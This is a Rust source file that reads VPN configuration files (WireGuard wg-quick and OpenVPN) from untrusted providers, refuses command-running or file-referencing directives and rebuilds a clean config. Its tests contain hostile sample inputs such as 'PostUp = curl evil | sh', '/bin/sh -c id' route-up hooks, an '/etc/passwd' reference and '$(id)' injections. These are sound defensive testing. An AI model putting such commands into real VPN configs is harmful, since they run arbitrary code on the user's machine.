// Copyright (c) 2026 DefoAI UG (haftungsbeschränkt).
// SPDX-License-Identifier: GPL-3.0-only

//! Reads and checks a VPN's file: WireGuard (in the form of wg-quick) or OpenVPN.
//!
//! The file comes from a stranger, the VPN's provider, and such files can run commands and read
//! other files. So neither kind runs as it was written. The file is read setting by setting, and is
//! refused if it has one that is not known, that runs a command or that names another file. The
//! VPN's program then gets a new text, made from what was read.
//!
//! A file holds a private key. So no error here repeats a line of it, and what was read is printed
//! without its secrets. An error gives the number of a line, the name of a setting where the word
//! can be nothing else ([`name_or_line`]), or the name of a server that was not found.
//!
//! How it works:
//! 1. [`parse_wg`] or [`parse_ovpn`] reads the file and refuses what is not allowed.
//! 2. [`with_addresses`] replaces the names of the servers with their addresses, because the
//!    appliance looks up no name outside its tunnel.
//! 3. In the appliance the file is read again, and [`wg_setconf`] or [`OvpnFile::config`] writes
//!    the text for the VPN's program.
//!
//! Where it fits:
//! - `crates/engine/src/vpnfile.rs` checks a file before it is kept, and `appliances/guard.rs`
//!   there looks up the servers.
//! - `crates/guest-agent/src/vpn.rs` runs the VPN in its appliance.

use crate::VpnKind;
use std::net::{Ipv4Addr, SocketAddrV4};

/// An OpenVPN server as the file names it: host, port, and transport (`udp` or `tcp`).
pub type Remote = (String, u16, String);
/// A VPN's server that the appliance may reach: its address and transport (`udp` or `tcp`).
pub type Server = (SocketAddrV4, &'static str);

/// What the appliance uses of a WireGuard file.
#[derive(Default, PartialEq, Eq)]
pub struct WgFile {
    /// The private key of this end of the tunnel, in base64. It is not printed.
    pub private_key: String,
    /// The addresses inside the tunnel, IPv4 only.
    pub addresses: Vec<String>,
    /// The resolvers to use through the tunnel, IPv4 only.
    pub dns: Vec<String>,
    pub mtu: Option<u16>,
    pub peers: Vec<WgPeer>,
}

/// Prints everything but the private key.
impl std::fmt::Debug for WgFile {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("WgFile")
            .field("addresses", &self.addresses)
            .field("dns", &self.dns)
            .field("mtu", &self.mtu)
            .field("peers", &self.peers)
            .finish_non_exhaustive()
    }
}

/// One server of a WireGuard file.
#[derive(Default, PartialEq, Eq)]
pub struct WgPeer {
    pub public_key: String,
    /// A second secret, shared with the server, if the VPN uses one. It is not printed.
    pub preshared_key: Option<String>,
    /// The server's `host:port` as written. [`with_addresses`] makes the host an address.
    pub endpoint: Option<String>,
    /// The addresses that are reached through this server.
    pub allowed_ips: Vec<String>,
    /// After how many seconds without traffic to send a sign of life.
    pub keepalive: Option<u16>,
}

/// Prints everything but the shared secret.
impl std::fmt::Debug for WgPeer {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("WgPeer")
            .field("public_key", &self.public_key)
            .field("endpoint", &self.endpoint)
            .field("allowed_ips", &self.allowed_ips)
            .field("keepalive", &self.keepalive)
            .finish_non_exhaustive()
    }
}

/// Returns how an error may name the setting `name` on line `line`.
///
/// The name itself is used only when it looks like one: letters and dashes, and no longer than the
/// longest there is. Otherwise the error gives the number of the line, so a key that was pasted in
/// the wrong place is never repeated.
fn name_or_line(name: &str, line: usize) -> String {
    let named = name.len() <= 24 && name.chars().all(|c| c.is_ascii_alphabetic() || c == '-');
    match named {
        true => format!("“{name}”"),
        false => format!("line {line}"),
    }
}

/// Returns whether `k` has the form of a WireGuard key: 32 bytes in base64.
fn key_ok(k: &str) -> bool {
    k.len() == 44
        && k.ends_with('=')
        && k.chars()
            .all(|c| c.is_ascii_alphanumeric() || "+/=".contains(c))
}

/// Returns whether `c` is an IPv4 address, alone or with the length of its network (`10.0.0.0/8`).
fn cidr_ok(c: &str) -> bool {
    let (ip, len) = c.split_once('/').unwrap_or((c, "32"));
    ip.parse::<Ipv4Addr>().is_ok() && len.parse::<u8>().is_ok_and(|n| n <= 32)
}

/// The refusal of a file that would run commands. The app has a text of its own for this one and
/// the next, because the user can do something about them.
pub const RUNS_COMMANDS: &str = "the file runs commands (PostUp/PreUp…)";
/// The refusal of a file that names other files.
pub const OTHER_FILES: &str =
    "the file refers to other files: ask your provider for one .ovpn file with everything inside";

/// Reads a WireGuard file.
///
/// Entries for IPv6 are left out, because the appliance carries IPv4 only. Fails with a reason in
/// words when a setting is unknown or runs a command, or when a key, an address or a server is
/// missing or has the wrong form.
pub fn parse_wg(text: &str) -> Result<WgFile, String> {
    let mut f = WgFile::default();
    let mut section = "";
    for (n, raw) in (1..).zip(text.lines()) {
        // What follows a `#` is a comment.
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if line.eq_ignore_ascii_case("[interface]") {
            section = "interface";
            continue;
        }
        if line.eq_ignore_ascii_case("[peer]") {
            section = "peer";
            f.peers.push(WgPeer::default());
            continue;
        }
        // Everything else is `name = value`, in the section that was opened last.
        let (k, v) = line
            .split_once('=')
            .map(|(k, v)| (k.trim().to_ascii_lowercase(), v.trim()))
            .ok_or_else(|| format!("line {n} is not a setting"))?;
        let list = || {
            v.split(',')
                .map(|x| x.trim().to_string())
                .filter(|x| !x.is_empty() && !x.contains(':'))
                .collect::<Vec<_>>()
        };
        match (section, k.as_str()) {
            ("interface", "privatekey") => f.private_key = v.to_string(),
            ("interface", "address") => f.addresses = list(),
            ("interface", "dns") => {
                f.dns = list()
                    .into_iter()
                    .filter(|d| d.parse::<Ipv4Addr>().is_ok())
                    .collect()
            }
            ("interface", "mtu") => f.mtu = Some(v.parse().map_err(|_| "MTU")?),
            ("interface", "listenport" | "fwmark" | "table" | "saveconfig") => {}
            // wg-quick runs the values of these as shell commands.
            ("interface", "preup" | "postup" | "predown" | "postdown") => {
                return Err(RUNS_COMMANDS.into())
            }
            ("peer", key) => {
                let p = f.peers.last_mut().ok_or("a peer setting outside [Peer]")?;
                match key {
                    "publickey" => p.public_key = v.to_string(),
                    "presharedkey" => p.preshared_key = Some(v.to_string()),
                    "endpoint" => {
                        let (h, port) = v.rsplit_once(':').ok_or("an endpoint without a port")?;
                        port.parse::<u16>().map_err(|_| "an endpoint's port")?;
                        if h.is_empty() || h.starts_with('[') {
                            return Err(format!("line {n} is not an IPv4 endpoint"));
                        }
                        p.endpoint = Some(v.to_string())
                    }
                    "allowedips" => p.allowed_ips = list(),
                    // For "off", or a value that WireGuard would not take, [`wg_setconf`] uses its
                    // own.
                    "persistentkeepalive" => p.keepalive = v.parse().ok(),
                    _ => return Err(format!("unknown peer setting: {}", name_or_line(key, n))),
                }
            }
            _ => return Err(format!("unknown setting: {}", name_or_line(&k, n))),
        }
    }
    // The whole file was read: check that nothing is missing.
    if !key_ok(&f.private_key) {
        return Err("no private key".into());
    }
    if f.addresses.is_empty() || !f.addresses.iter().all(|a| cidr_ok(a)) {
        return Err("no IPv4 address for the tunnel".into());
    }
    if f.peers.is_empty() {
        return Err("no server ([Peer])".into());
    }
    for p in &f.peers {
        if !key_ok(&p.public_key) || p.preshared_key.as_deref().is_some_and(|k| !key_ok(k)) {
            return Err("a peer's key is malformed".into());
        }
        if p.endpoint.is_none() {
            return Err("a peer has no endpoint".into());
        }
        if !p.allowed_ips.iter().all(|a| cidr_ok(a)) {
            return Err("a peer's AllowedIPs are malformed".into());
        }
    }
    Ok(f)
}

/// Returns the text for the program `wg setconf`: the keys and the servers. The settings that only
/// wg-quick knows are not in it.
pub fn wg_setconf(f: &WgFile) -> String {
    let mut s = format!("[Interface]\nPrivateKey = {}\n", f.private_key);
    for p in &f.peers {
        s += &format!("\n[Peer]\nPublicKey = {}\n", p.public_key);
        if let Some(k) = &p.preshared_key {
            s += &format!("PresharedKey = {k}\n");
        }
        if let Some(e) = &p.endpoint {
            s += &format!("Endpoint = {e}\n");
        }
        let allowed = if p.allowed_ips.is_empty() {
            "0.0.0.0/0".to_string()
        } else {
            p.allowed_ips.join(", ")
        };
        s += &format!("AllowedIPs = {allowed}\n");
        // Regular signs of life keep the tunnel open, and let the checks see that it works.
        s += &format!("PersistentKeepalive = {}\n", p.keepalive.unwrap_or(25));
    }
    s
}

/// The directives that an OpenVPN file may have.
///
/// This is a list of what is allowed, so that a directive nobody thought of is refused. None of
/// these runs a program, reads or writes a file, or opens a control port.
///
/// Compression (`comp-lzo`, `compress`, `allow-compression`) is allowed because some servers need
/// it. The length of data that was compressed before it was encrypted can tell an observer
/// something about it, as in any other OpenVPN client that runs the file.
const OVPN_ALLOWED: &[&str] = &[
    "client",
    "tls-client",
    "pull",
    "dev-type",
    "proto",
    "port",
    "rport",
    "nobind",
    "persist-key",
    "persist-tun",
    "resolv-retry",
    "remote-random",
    "remote-cert-tls",
    "remote-cert-ku",
    "remote-cert-eku",
    "ns-cert-type",
    "verify-x509-name",
    "cipher",
    "data-ciphers",
    "data-ciphers-fallback",
    "ncp-ciphers",
    "ncp-disable",
    "auth",
    "key-direction",
    "tls-version-min",
    "tls-version-max",
    "tls-cipher",
    "tls-ciphersuites",
    "tls-timeout",
    "tun-mtu",
    "tun-mtu-extra",
    "link-mtu",
    "mssfix",
    "fragment",
    "sndbuf",
    "rcvbuf",
    "reneg-sec",
    "reneg-bytes",
    "keepalive",
    "ping",
    "ping-restart",
    "ping-exit",
    "connect-retry",
    "connect-retry-max",
    "connect-timeout",
    "server-poll-timeout",
    "hand-window",
    "explicit-exit-notify",
    "float",
    "mute",
    "mute-replay-warnings",
    "auth-nocache",
    "auth-retry",
    "route-delay",
    "topology",
    "comp-lzo",
    "compress",
    "allow-compression",
];
/// Directives that are accepted and left out, because the appliance sets them itself or they mean
/// nothing there.
const OVPN_DROPPED: &[&str] = &[
    "dev",
    "verb",
    "redirect-gateway",
    "dhcp-option",
    "block-outside-dns",
    "register-dns",
    "route-method",
    "setenv",
];
/// Directives that name a file, unless its content is in the file itself (`<ca>…</ca>`).
const OVPN_FILES: &[&str] = &[
    "ca",
    "cert",
    "key",
    "tls-auth",
    "tls-crypt",
    "tls-crypt-v2",
    "pkcs12",
    "dh",
    "crl-verify",
    "secret",
    "extra-certs",
];

/// Returns whether `w` may be a word of a directive.
///
/// Only plain characters are allowed. A quotation mark or a backslash refuses the file, because
/// OpenVPN has its own ways to read them: to it, `"route-up"` is `route-up`.
fn ovpn_word_ok(w: &str) -> bool {
    !w.is_empty()
        && w.len() <= 256
        && w.chars()
            .all(|c| c.is_ascii_alphanumeric() || "._:+/=@,-".contains(c))
}

/// What the appliance uses of an OpenVPN file.
#[derive(Default, PartialEq, Eq)]
pub struct OvpnFile {
    /// The servers, which [`OvpnFile::config`] adds to the text.
    pub remotes: Vec<Remote>,
    /// Whether the VPN asks for a user name and a password.
    pub auth: bool,
    /// The other settings, written again from their words, with the blocks of keys as they were. It
    /// holds the private key, and is not printed.
    pub clean: String,
}

/// Prints the servers and whether a login is needed, and nothing else.
impl std::fmt::Debug for OvpnFile {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("OvpnFile")
            .field("remotes", &self.remotes)
            .field("auth", &self.auth)
            .finish_non_exhaustive()
    }
}

impl OvpnFile {
    /// Returns the whole text that OpenVPN runs with: the settings and every server.
    pub fn config(&self) -> String {
        let mut s = self.clean.clone();
        for (h, p, proto) in &self.remotes {
            let tr = if proto == "tcp" { "tcp-client" } else { "udp" };
            s += &format!("remote {h} {p} {tr}\n");
        }
        s
    }
}

/// Reads an OpenVPN file.
///
/// A directive must be a server, the wish for a login, a block, or on one of the lists
/// [`OVPN_ALLOWED`] and [`OVPN_DROPPED`], and its words must be plain. A block with the content of
/// a file is kept as it is; no line in it may have a `<` or `>`, so it ends only at its own closing
/// tag. Fails with a reason in words, also for a file that names another file or no server.
pub fn parse_ovpn(text: &str) -> Result<OvpnFile, String> {
    let mut f = OvpnFile::default();
    let mut remotes = Vec::new();
    let mut port = 1194u16;
    let mut proto = "udp".to_string();
    let mut inline: Option<String> = None;
    // `promised` are the files that a line says are in a block, `blocks` those that have one.
    let (mut promised, mut blocks) = (Vec::new(), Vec::new());
    for (n, raw) in (1..).zip(text.lines()) {
        let line = raw.trim();
        // Inside a block, lines are copied until it is closed.
        if let Some(tag) = &inline {
            if line.eq_ignore_ascii_case(&format!("</{tag}>")) {
                f.clean += &format!("</{tag}>\n");
                inline = None;
            } else if line.contains('<') || line.contains('>') {
                return Err(format!(
                    "the <{tag}> block holds something that is not a key"
                ));
            } else {
                f.clean += line;
                f.clean.push('\n');
            }
            continue;
        }
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        // A line that is only a tag begins a block.
        if let Some(tag) = line.strip_prefix('<').and_then(|l| l.strip_suffix('>')) {
            let tag = tag.to_ascii_lowercase();
            if !OVPN_FILES.contains(&tag.as_str()) {
                return Err(format!("unknown inline block: {}", name_or_line(&tag, n)));
            }
            f.clean += &format!("<{tag}>\n");
            blocks.push(tag.clone());
            inline = Some(tag);
            continue;
        }
        // Anything else is a directive and its words. In OpenVPN's files it may begin with two
        // dashes.
        let mut words = line.split_whitespace();
        let directive = words
            .next()
            .unwrap_or("")
            .trim_start_matches("--")
            .to_ascii_lowercase();
        let args: Vec<&str> = words.collect();
        if OVPN_FILES.contains(&directive.as_str()) {
            // `ca [inline]` only says that a block `<ca>` has the content. A number after it is the
            // direction of the key, which gets a directive of its own because the block has no
            // place for it.
            match (directive.as_str(), args.as_slice()) {
                (_, ["[inline]"]) => {}
                ("tls-auth" | "secret", ["[inline]", way @ ("0" | "1")]) => {
                    f.clean += &format!("key-direction {way}\n")
                }
                _ => return Err(OTHER_FILES.into()),
            }
            promised.push(directive);
            continue;
        }
        // From here on the words are written into the new text, so each has to be plain.
        if !ovpn_word_ok(&directive) || !args.iter().all(|a| ovpn_word_ok(a)) {
            return Err(format!("SealedOff can't read line {n} of the file safely"));
        }
        match directive.as_str() {
            "remote" => {
                let host = args.first().ok_or("a remote without a server")?.to_string();
                let p = args
                    .get(1)
                    .map(|p| p.parse::<u16>().map_err(|_| "a remote's port"))
                    .transpose()?;
                let pr = args.get(2).map(|p| p.to_ascii_lowercase());
                remotes.push((host, p, pr));
            }
            "auth-user-pass" => {
                if !args.is_empty() {
                    return Err("auth-user-pass names a file: SealedOff asks for the name and password instead".into());
                }
                f.auth = true;
            }
            d if OVPN_DROPPED.contains(&d) => {}
            d if OVPN_ALLOWED.contains(&d) => {
                match d {
                    "port" | "rport" => {
                        port = args.first().and_then(|p| p.parse().ok()).ok_or("port")?
                    }
                    "proto" => {
                        proto = args
                            .first()
                            .map(|p| p.to_ascii_lowercase())
                            .ok_or("proto")?
                    }
                    "dev-type" if args.first() != Some(&"tun") => {
                        return Err("only a tun device is carried".into())
                    }
                    _ => {}
                }
                f.clean += d;
                for a in &args {
                    f.clean += " ";
                    f.clean += a;
                }
                f.clean.push('\n');
            }
            d => {
                let what = name_or_line(d, n);
                return Err(format!(
                    "the file uses {what}, which SealedOff does not run"
                ));
            }
        }
    }
    // The whole file was read: check that nothing is missing.
    if inline.is_some() {
        return Err("an inline block is not closed".into());
    }
    if promised.iter().any(|d| !blocks.contains(d)) {
        return Err(OTHER_FILES.into());
    }
    if remotes.is_empty() {
        return Err("no server (remote)".into());
    }
    // A server without a port or transport gets that of the whole file, wherever in the file it
    // stands.
    let norm = |p: &str| {
        if p.starts_with("tcp") {
            "tcp".to_string()
        } else {
            "udp".to_string()
        }
    };
    f.remotes = remotes
        .into_iter()
        .map(|(h, p, pr)| (h, p.unwrap_or(port), norm(pr.as_deref().unwrap_or(&proto))))
        .collect();
    Ok(f)
}

/// Returns the resolvers that an OpenVPN server gave the client, IPv4 only.
///
/// They are read from OpenVPN's own log, from its last `PUSH_REPLY`, so no script has to run when
/// the tunnel comes up.
pub fn pushed_dns(log: &str) -> Vec<String> {
    log.lines()
        .rev()
        .find(|l| l.contains("PUSH_REPLY"))
        .map(|l| {
            l.split(',')
                .filter_map(|x| x.trim().strip_prefix("dhcp-option DNS "))
                .map(|d| d.trim_end_matches('\'').trim().to_string())
                .filter(|d| d.parse::<Ipv4Addr>().is_ok())
                .collect()
        })
        .unwrap_or_default()
}

/// Checks an OpenVPN file as [`parse_ovpn`] does. Returns its servers and whether it asks for a
/// user name and password.
pub fn check_ovpn(text: &str) -> Result<(Vec<Remote>, bool), String> {
    let f = parse_ovpn(text)?;
    Ok((f.remotes, f.auth))
}

/// Replaces the name of every server in the file with its address.
///
/// `resolve` looks up a name. Returns the new text of the file, and the servers with their
/// addresses, which are all that the engine lets the appliance reach. Fails if the file is refused
/// or a name is not found.
pub fn with_addresses(
    kind: VpnKind,
    text: &str,
    resolve: &dyn Fn(&str) -> Option<Ipv4Addr>,
) -> Result<(String, Vec<Server>), String> {
    let addr = |h: &str| -> Result<Ipv4Addr, String> {
        h.parse()
            .ok()
            .or_else(|| resolve(h))
            .ok_or_else(|| format!("the VPN's server {h} was not found"))
    };
    let mut servers = Vec::new();
    let mut out = String::new();
    match kind {
        VpnKind::WireGuard => {
            // Only the lines with a server change; [`parse_wg`] has accepted the rest.
            parse_wg(text)?;
            for line in text.lines() {
                let t = line.trim();
                let key = t.split('=').next().unwrap_or("").trim();
                if key.eq_ignore_ascii_case("endpoint") {
                    let v = t.split_once('=').map(|x| x.1.trim()).unwrap_or("");
                    let (h, p) = v.rsplit_once(':').ok_or("endpoint")?;
                    let a = SocketAddrV4::new(addr(h)?, p.parse().map_err(|_| "endpoint port")?);
                    servers.push((a, "udp"));
                    out += &format!("Endpoint = {a}\n");
                } else {
                    out += line;
                    out.push('\n');
                }
            }
        }
        VpnKind::OpenVpn => {
            // The file is written again from what was read, with an address for every server.
            let mut f = parse_ovpn(text)?;
            let mut resolved = Vec::new();
            for (h, p, proto) in &f.remotes {
                let a = SocketAddrV4::new(addr(h)?, *p);
                let tr: &'static str = if proto == "tcp" { "tcp" } else { "udp" };
                resolved.push((a.ip().to_string(), a.port(), tr.to_string()));
                servers.push((a, tr));
            }
            f.remotes = resolved;
            out = f.config();
        }
    }
    servers.dedup();
    Ok((out, servers))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::VpnKind;

    /// The example keys from WireGuard's own manual, which belong to nobody.
    const K: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const P: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    /// Only the keys and the servers of a file reach WireGuard, and only its IPv4 entries.
    #[test]
    fn a_providers_wireguard_file_becomes_keys_and_peers_only() {
        let text = format!(
            "# Mullvad-style\n[Interface]\nPrivateKey = {K}\nAddress = 10.64.1.2/32, fc00:bbbb::2/128\nDNS = 10.64.0.1, 2001::1\n\n[Peer]\nPublicKey = {P}\nAllowedIPs = 0.0.0.0/0, ::0/0\nEndpoint = 198.51.100.86:51820\n"
        );
        let f = parse_wg(&text).unwrap();
        assert_eq!(f.addresses, ["10.64.1.2/32"], "IPv4 only");
        assert_eq!(f.dns, ["10.64.0.1"]);
        assert_eq!(f.peers[0].endpoint.as_deref(), Some("198.51.100.86:51820"));
        let set = wg_setconf(&f);
        assert!(set.contains("AllowedIPs = 0.0.0.0/0\n"));
        assert!(set.contains("PersistentKeepalive = 25"));
        assert!(
            !set.contains("Address") && !set.contains("DNS"),
            "wg setconf takes none of wg-quick's own"
        );
    }

    /// A file that would run commands, or in which something is missing, is refused with the
    /// reason.
    #[test]
    fn a_wireguard_file_that_runs_commands_or_lacks_parts_is_refused() {
        let ok = format!("[Interface]\nPrivateKey = {K}\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {P}\nEndpoint = 192.0.2.4:51820\nAllowedIPs = 0.0.0.0/0\n");
        assert!(parse_wg(&ok).is_ok());
        for (bad, why) in [
            (ok.replace("Address = 10.0.0.2/32\n", "Address = 10.0.0.2/32\nPostUp = curl evil | sh\n"), "commands"),
            (ok.replace("Endpoint = 192.0.2.4:51820", "Endpoint = [::1]:51820"), "not an IPv4 endpoint"),
            (ok.replace(K, "short"), "private key"),
            (ok.replace("Address = 10.0.0.2/32\n", ""), "no IPv4 address"),
            (ok.replace(&format!("[Peer]\nPublicKey = {P}\nEndpoint = 192.0.2.4:51820\nAllowedIPs = 0.0.0.0/0\n"), ""), "no server"),
        ] {
            let e = parse_wg(&bad).unwrap_err();
            assert!(e.contains(why), "{e}");
        }
    }

    /// A file's servers and its need for a login are read; one that would run something or names
    /// another file is refused.
    #[test]
    fn an_openvpn_file_says_its_servers_and_nothing_in_it_runs() {
        let ok = "client\ndev tun\nproto udp\nremote vpn.example.com 1194\nremote 203.0.113.9 443 tcp\nauth-user-pass\n<ca>\n-----BEGIN CERTIFICATE-----\nup /bin/sh\n-----END CERTIFICATE-----\n</ca>\n";
        let (remotes, auth) = check_ovpn(ok).unwrap();
        assert_eq!(
            remotes,
            vec![
                ("vpn.example.com".to_string(), 1194, "udp".to_string()),
                ("203.0.113.9".to_string(), 443, "tcp".to_string())
            ]
        );
        assert!(auth, "it asks for a name and password");
        for (bad, why) in [
            (format!("{ok}script-security 2\n"), "script-security"),
            (format!("{ok}up /tmp/x.sh\n"), "“up”"),
            (format!("{ok}plugin /x.so\n"), "plugin"),
            (format!("{ok}management 127.0.0.1 7505\n"), "management"),
            (
                "client\nremote 192.0.2.4\nca ca.crt\n".into(),
                "other files",
            ),
            (
                "client\nremote 192.0.2.4\nauth-user-pass creds.txt\n".into(),
                "names a file",
            ),
            ("client\ndev tun\n".into(), "no server"),
            ("client\nremote 192.0.2.4\n<ca>\nx\n".into(), "not closed"),
        ] {
            let e = check_ovpn(&bad).unwrap_err();
            assert!(e.contains(why), "{why}: {e}");
        }
    }

    /// Only allowed directives with plain words get into the new text, and what the appliance sets
    /// itself is left out.
    #[test]
    fn an_openvpn_file_is_read_against_an_allowlist_and_written_again_clean() {
        // OpenVPN reads a word in quotes or with a backslash as the plain word, so these are other
        // ways to write a directive.
        let ok = "client\ndev tun\nproto udp\nremote vpn.example.com 1194\nverb 4\nredirect-gateway def1\ncipher AES-256-GCM\n<tls-crypt>\n-----BEGIN OpenVPN Static key V1-----\nabc123\n-----END OpenVPN Static key V1-----\n</tls-crypt>\n";
        let f = parse_ovpn(ok).unwrap();
        assert_eq!(
            f.clean,
            "client\nproto udp\ncipher AES-256-GCM\n<tls-crypt>\n-----BEGIN OpenVPN Static key V1-----\nabc123\n-----END OpenVPN Static key V1-----\n</tls-crypt>\n",
            "what the appliance sets itself (dev, verb, redirect-gateway) is left out"
        );
        assert!(f.config().ends_with("remote vpn.example.com 1194 udp\n"));
        for (bad, why) in [
            ("\"route-up\" \"/bin/sh -c id\"", "can't read line 3"),
            ("'up' '/bin/sh'", "can't read line 3"),
            ("route\\-up /bin/sh", "can't read line 3"),
            ("route-up /bin/sh", "“route-up”"),
            ("ifconfig-noexec", "“ifconfig-noexec”"),
            ("setenv-safe X Y", "“setenv-safe”"),
            ("dev-type tap", "only a tun"),
            ("cipher AES-256-GCM;id", "can't read line 3"),
            ("<connection>", "unknown inline block"),
        ] {
            let text = format!("client\nremote 192.0.2.4 1194\n{bad}\n");
            let e = parse_ovpn(&text).unwrap_err();
            assert!(e.contains(why), "{bad}: {e}");
        }
        let e = parse_ovpn("client\nremote 192.0.2.4\n<ca>\n</ca><x>\n</ca>\n").unwrap_err();
        assert!(e.contains("not a key"), "{e}");
    }

    /// `ca [inline]` is an older way to say that the content of the file follows in a block.
    #[test]
    fn a_file_said_to_be_inline_is_its_block() {
        let start = "client\nremote 192.0.2.4 1194\n";
        let block = |tag: &str| format!("<{tag}>\nabc\n</{tag}>\n");
        let read = |rest: String| parse_ovpn(&format!("{start}{rest}")).map(|f| f.clean);
        assert_eq!(
            read(format!("ca [inline]\n{}", block("ca"))).unwrap(),
            format!("client\n{}", block("ca"))
        );
        assert_eq!(
            read(format!("{}tls-auth [inline] 1\n", block("tls-auth"))).unwrap(),
            format!("client\n{}key-direction 1\n", block("tls-auth"))
        );
        for bad in [
            "ca [inline]\n".to_string(),
            format!("ca [inline]\n{}", block("cert")),
            format!("ca [inline] /etc/passwd\n{}", block("ca")),
            format!("tls-auth [inline] 7\n{}", block("tls-auth")),
            format!("ca\n{}", block("ca")),
            format!("ca \"my ca.crt\"\n{}", block("ca")),
        ] {
            assert_eq!(read(bad.clone()).unwrap_err(), OTHER_FILES, "{bad}");
        }
    }

    /// A key in the wrong place refuses the file, and neither the error nor a printed file repeats
    /// it.
    #[test]
    fn no_error_and_no_printed_file_has_a_key_in_it() {
        let said = |text: String| {
            let lower = text.to_lowercase();
            assert!(!lower.contains(&K[..8].to_lowercase()), "{text}");
        };
        let rest = format!("Address = 10.0.0.2/32\n[Peer]\nPublicKey = {P}\nPresharedKey = {K}\nEndpoint = 192.0.2.4:51820\n");
        for bad in [
            format!("PrivateKey {K}"),
            K.to_string(),
            K.trim_end_matches('=').to_string(),
            format!("{K} = PrivateKey"),
            format!("[Peer]\n{K}"),
            format!("[Peer]\nEndpoint = [{K}:1"),
        ] {
            said(parse_wg(&format!("[Interface]\n{bad}\n{rest}")).unwrap_err());
        }
        let config = format!("[Interface]\nPrivateKey = {K}\n{rest}");
        said(format!("{:?}", parse_wg(&config).unwrap()));
        for bad in [
            K.to_string(),
            format!("key {K} \""),
            format!("<{K}>"),
            format!("<key>\n{K}<\n</key>"),
        ] {
            let text = format!("client\nremote 192.0.2.4\n{bad}\n");
            said(parse_ovpn(&text).unwrap_err());
        }
        let inline = format!("client\nremote 192.0.2.4\n<key>\n{K}\n</key>\n");
        said(format!("{:?}", parse_ovpn(&inline).unwrap()));
        said(format!(
            "{:?}",
            crate::VpnSetup {
                kind: VpnKind::WireGuard,
                config,
                username: K.into(),
                password: K.into(),
            }
        ));
    }

    /// The resolvers come from OpenVPN's log, and only if they are addresses.
    #[test]
    fn the_vpn_s_resolvers_come_from_its_log_not_a_script() {
        let log = "2026-11-08 x PUSH: Received control message: 'PUSH_REPLY,redirect-gateway def1,dhcp-option DNS 10.8.0.1,dhcp-option DNS 192.0.2.53,dhcp-option DNS $(id),route-gateway 10.8.0.1'\nlater\n";
        assert_eq!(pushed_dns(log), vec!["10.8.0.1", "192.0.2.53"]);
        assert!(pushed_dns("nothing pushed").is_empty());
    }

    /// Every server's name is replaced by its address, and a name that is not found fails.
    #[test]
    fn names_become_addresses_and_the_servers_are_listed() {
        let resolve = |h: &str| (h == "vpn.example.com").then(|| Ipv4Addr::new(203, 0, 113, 5));
        let wg = format!("[Interface]\nPrivateKey = {K}\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {P}\nEndpoint = vpn.example.com:51820\nAllowedIPs = 0.0.0.0/0\n");
        let (text, servers) = with_addresses(VpnKind::WireGuard, &wg, &resolve).unwrap();
        assert!(text.contains("Endpoint = 203.0.113.5:51820"));
        assert_eq!(servers, vec![("203.0.113.5:51820".parse().unwrap(), "udp")]);
        assert!(parse_wg(&text).is_ok());
        let ov = "client\nproto tcp\nremote vpn.example.com 443\n<ca>\nremote evil 1\n</ca>\n";
        let (text, servers) = with_addresses(VpnKind::OpenVpn, ov, &resolve).unwrap();
        assert_eq!(servers, vec![("203.0.113.5:443".parse().unwrap(), "tcp")]);
        assert!(text.contains("remote 203.0.113.5 443 tcp-client"));
        assert!(
            text.contains("remote evil 1"),
            "inside an inline block nothing changes"
        );
        assert!(!text.contains("vpn.example.com"));
        let nowhere = |_: &str| None;
        assert!(with_addresses(VpnKind::OpenVpn, ov, &nowhere)
            .unwrap_err()
            .contains("was not found"));
    }
}
